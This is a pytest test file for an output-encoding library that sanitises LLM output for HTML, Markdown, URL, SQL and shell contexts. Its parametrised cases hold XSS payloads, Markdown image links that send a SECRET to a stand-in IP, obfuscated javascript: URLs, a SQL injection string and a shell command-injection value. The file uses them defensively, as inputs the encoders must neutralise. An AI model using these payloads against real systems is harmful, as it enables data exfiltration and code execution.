import os
import sqlite3

import pytest

from llm_output_gate import encoders as E
from llm_output_gate import oracles as O


def db():
    c = sqlite3.connect(":memory:")
    c.execute("CREATE TABLE users(name TEXT, secret TEXT)")
    c.executemany("INSERT INTO users VALUES (?, ?)", [("alice", "s1"), ("bob", "s2")])
    return c


def test_html_body_has_no_tag_and_round_trips():
    out = E.html_body("<script>alert(1)</script> a < b & c")
    assert "<" not in out and ">" not in out
    assert not O.html_body_exec(out)


def test_html_attr_quote_breakout_is_encoded():
    out = E.html_attr('x" onmouseover="alert(1)')
    assert '"' not in out and "'" not in out
    assert not O.html_attr_exec(out)


def test_oracle_flags_unencoded_quote():
    assert O.html_attr_exec('x" onmouseover="alert(1)')
    assert O.html_body_exec("<img src=x onerror=alert(1)>")


@pytest.mark.parametrize("md", [
    "![x](https://203.0.113.9/p.png?d=SECRET)",
    "[click](https://203.0.113.9/?c=SECRET)",
    "![x](https://docs.example.org/a.png?d=SECRET)",
    "[x](javascript:alert(1))",
    "[x](JaVaScRiPt:alert(1))",
    "[x]( javascript:alert(1))",
    "[x](java\tscript:alert(1))",
    "[x](data:text/html;base64,PHNjcmlwdD4=)",
    "[x](&#106;avascript:alert(1))",
    "![x](https://203.0.113.9/(a(b(c)))?d=S)",
    "[[x](javascript:a)](javascript:b)",
    "<script>alert(1)</script>",
    "<img src=\"https://203.0.113.9/p?d=S\">",
    "![x][r]\n\n[r]: https://203.0.113.9/p?d=S",
])
def test_markdown_attacks_neutralized(md):
    assert O.md_exec(md)
    assert not O.md_exec(E.markdown(md))


@pytest.mark.parametrize("md", [
    "[Docs](https://docs.example.org/guide)",
    "[Search](https://docs.example.org/search?q=encoding)",
    "![logo](https://docs.example.org/img/logo.png)",
    "```python\nx = 1 < 2\nprint('![a](http://203.0.113.9/p?d=1)')\n```",
    "Use `<div>` and `[a](javascript:x)` as examples",
    "Given $x < 5$ and $y > 3$, $$\\int_0^1 x^2 dx$$",
])
def test_markdown_benign_unchanged(md):
    assert E.markdown(md) == md


def test_url_variants():
    for bad in ["javascript:alert(1)", "JAVASCRIPT:alert(1)", " javascript:alert(1)", "java\tscript:x",
                "//203.0.113.9/", "/\\203.0.113.9", "https://docs.example.org@203.0.113.9/",
                "https://docs.example.org.attacker.example.net/", "data:text/html,x", "http://example.org/"]:
        assert E.safe_url(bad) == "/", bad
    assert E.safe_url(" https://docs.example.org/a?b=1 ") == "https://docs.example.org/a?b=1"
    assert E.safe_url("/dashboard") == "/dashboard"


def test_sql_parameterized_is_the_only_path():
    c = db()
    assert E.sql_query(c, "by_name", "' OR '1'='1") == []
    assert E.sql_query(c, "by_name", "alice") == [("alice",)]
    assert c.execute("SELECT COUNT(*) FROM users").fetchone()[0] == 2
    with pytest.raises(KeyError):
        E.sql_query(c, "SELECT * FROM users WHERE name = 'x'", "x")


def test_shell_argv_list_never_shell(tmp_path):
    canary = tmp_path / "pwned"
    v = f"x; touch {canary}"
    assert E.build_argv("printf", ["%s"], v) == ["printf", "%s", v]
    assert E.shell_run(v) == v.encode()
    assert not os.path.exists(canary)
    with pytest.raises(E.OutputRejected):
        E.build_argv("printf", ["%s"], "a\x00b")
    with pytest.raises(E.OutputRejected):
        E.run_argv("printf %s x")
